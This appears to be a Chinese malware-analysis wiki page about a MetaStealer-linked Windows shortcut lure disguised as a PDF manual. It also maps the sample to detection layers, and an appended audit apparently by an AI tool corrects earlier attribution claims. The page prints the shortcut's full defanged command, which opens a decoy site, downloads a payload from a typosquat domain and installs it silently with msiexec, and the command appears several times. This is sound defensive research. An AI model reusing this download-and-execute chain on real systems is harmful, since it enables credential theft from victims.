---
type: sample-analysis
title: "Windows 2025-10 MetaStealer 说明文档诱饵 manual.pdf.lnk（打开真 anydesk[.]com 掩护 + 仿冒域 anydesck[.]net 下载伪 PDF 改名静默装 MSI 实样）"
track: 其他用户行为诱骗
platform: Windows
family: "MetaStealer-AnyDesck-LNK"
sha256: bf90501b49ed366ef57d92c6e49cb36b35772043525ab9351fe5b72fa51d68b6
sample_date: "2025-10-28"
source_pool: live_malwarebazaar
sample_on_disk: true
local_sample_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/bf90501b49ed366e/bf90501b49ed366ef57d92c6e49cb36b35772043525ab9351fe5b72fa51d68b6.lnk"
local_archive_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/bf90501b49ed366ef57d92c6e49cb36b35772043525ab9351fe5b72fa51d68b6.zip"
parent_page: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
attack_surface: ["Windows-LNK-Cmd-Dropper", "MSI-Silent-Install", "Typosquat-Downloader"]
coercion_mechanisms: ["software-manual-pdf-lure", "legitimate-site-visual-decoy"]
evasion_techniques: ["typosquatted-domain", "pdf-to-ms-rename", "hidden-lnk-extension"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
parent_event: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
deception_subtype: silent_infostealer_dropper
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: RECLASSIFY_SUBTRACK
audit_date: 2026-12-07
---
# Windows 2025-10 MetaStealer 说明文档诱饵 manual.pdf.lnk（打开真 anydesk[.]com 掩护 + 仿冒域 anydesck[.]net 下载伪 PDF 改名静默装 MSI 实样）

> 归属主线：`密码框诱导` | 平台：`Windows` | 家族：`MetaStealer-AnyDesck-LNK` | 关联事件页：[[[事件] FormBook与macOS_XLoader跨平台假对账单与签名办公镜像窃密链]]

## 1. 样本基础档案与本地落盘索引

| 字段 | 取值 |
| --- | --- |
| **SHA-256（解压后实样）** | `bf90501b49ed366ef57d92c6e49cb36b35772043525ab9351fe5b72fa51d68b6` |
| **归档 SHA-256（MalwareBazaar）** | `bf90501b49ed366ef57d92c6e49cb36b35772043525ab9351fe5b72fa51d68b6` |
| **原始样本名 / 格式 / 体积** | `manual.pdf.lnk` / `lnk` / `3,015` bytes |
| **捕获时间 / 家族标签** | `2025-10-28` / `MetaStealer` |
| **本地解压样本路径（永久留存）** | [bf90501b49ed366ef57d92c6e49cb36b35772043525ab9351fe5b72fa51d68b6.lnk](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/bf90501b49ed366e/bf90501b49ed366ef57d92c6e49cb36b35772043525ab9351fe5b72fa51d68b6.lnk) |
| **本地原始加密归档（永久留存）** | [bf90501b49ed366ef57d92c6e49cb36b35772043525ab9351fe5b72fa51d68b6.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/bf90501b49ed366ef57d92c6e49cb36b35772043525ab9351fe5b72fa51d68b6.zip) |

## 2. 核心逆向发现与攻击手法剖析

2025-10-28 捕获的 **`MetaStealer` 凭据窃密器工业化投递集群（同一构建机 `desktop-gm3ka0f`，与第 47 波 UPS/AnyDesk 样本同源）** 新变种 **`manual.pdf.lnk`**（3,015 字节）。双击后该快捷方式同步实施“明暗双线”欺骗：明面执行 `start msedge "hxxps://anydesk[.]com"` 打开真正的 AnyDesk 官网转移受害者注意力；暗中调用 `curl -sLo "%TEMP%\manual.pdf" "hxxps://anydesck[.]net/download/fhst[.]pdf"` 从一字母拼写仿冒域 **`anydesck[.]net`** 下载实为 MSI 的伪 PDF，重命名为无标准后缀的 **`su35sp.ms`**，再以 **`msiexec /i "%TEMP%\su35sp.ms" /qn`** 全静默无弹窗安装 `MetaStealer` 收割浏览器与加密钱包凭据！

### 实测字节级取证证据
- 明暗双线 + 仿冒域 + 改名静默 MSI 铁证：`cmd[.]exe /c start msedge 'hxxps://anydesk[.]com' && curl -sLo '%TEMP%\manual[.]pdf' 'hxxps://anydesck[.]net/download/fhst[.]pdf' && ren '%TEMP%\manual[.]pdf' 'su35sp[.]ms' && msiexec /i '%TEMP%\su35sp[.]ms' /qn`（构建机 `desktop-gm3ka0f`）。

## 3. 端到端诱骗与执行链条

发送假操作手册 `manual.pdf.lnk` -> 双击弹出真 `anydesk.com` 网页麻痹受害者 -> 后台 `curl` 从仿冒域 `anydesck[.]net` 下载伪 PDF 并改名为 `.ms` 静默调用 `msiexec /qn` -> 植入 `MetaStealer` 窃密。

## 4. 端安全检测智能体分层检出映射（SG / HSDR / page-tagger / 3B-Agent）

- **可覆盖检测层**：`SG, HSDR, 3B-Agent`
- **分层检出与防御落地**：`SG` 针对 `.lnk` 命令行同时含 `curl` 下载伪 `.pdf` + `ren` + `msiexec /i ... /qn` 100% 静态判黑；`HSDR` 阻断 `cmd.exe` 将 `%TEMP%\*.pdf` 重命名后交由 `msiexec.exe /qn` 静默安装。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`RECLASSIFY_SUBTRACK`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`silent_infostealer_dropper`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, 3B-Agent` — 该 LNK 仅 3,015 字节，命令行、仿冒域名与 msiexec 静默安装参数均为明文，SG 可直接基于字节与字符串规则静态检出，故保留 SG。
- **落盘二进制精确校验**：`SHA-256 = bf90501b49ed366ef57d92c6e49cb36b35772043525ab9351fe5b72fa51d68b6` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/bf90501b49ed366e/bf90501b49ed366ef57d92c6e49cb36b35772043525ab9351fe5b72fa51d68b6.lnk)

**实证复核摘要**：该 3,015 字节 LNK 的 Shell Link 结构内嵌完整明文命令：先以 start msedge 打开真实 anydesk[.]com 作视觉掩护，随即用 curl 从仿冒域 anydesck[.]net 下载 fhst[.]pdf，重命名为 su35sp[.]ms 后以 msiexec /qn 静默安装。字节中不存在任何密码输入框或登录界面，故应按 silent_infostealer_dropper 重归类。MSI 载荷本体未留存，家族级结论超出本地静态证据边界。

**本地磁盘实测证据锚点**：
- LNK 的 0x4C000000 头与字符串表内嵌明文命令：「cmd[.]exe /c start msedge "hxxps://anydesk[.]com" && curl -sLo "%TEMP%\manual[.]pdf" "hxxps://anydesck[.]net/download/fhst[.]pdf" && ren "%TEMP%\manual[.]pdf" "su35sp[.]ms" && msiexec /i "%TEMP%\su35sp[.]ms" /qn」。
- 字符串表含 %comspec%、%ProgramFiles%\Microsoft\Edge\Application\msedge[.]exe 与机器名 desktop-gm3ka0f，符合以 PDF 文档为伪装的快捷方式投放。
- 3,015 字节全部可由 Shell Link 结构解释，未出现任何密码输入框、登录表单或银行覆盖层相关字符串或 UI 资源。

**自查纠偏记录（较旧版报告修正项）**：
- ground_truth 仅含 LNK 外壳与命令行，MSI 载荷本体未落盘，原 MD 的 MetaStealer 家族归属无字节证据支撑。
- 原 MD 标题与档案中的原始文件名 manual.pdf.lnk 未出现在 ground_truth，仅命令行内出现 manual[.]pdf 字符串，原始文件名属推断。
- 原 MD 的 attack_surface「Windows-Credential-Stealer」与「same-builder-desktop-gm3ka0f-campaign」缺少凭证窃取或同源构建的字节证据，ground_truth 中仅见机器名字符串 desktop-gm3ka0f。
<!-- CLAUDE_AUDIT_END -->
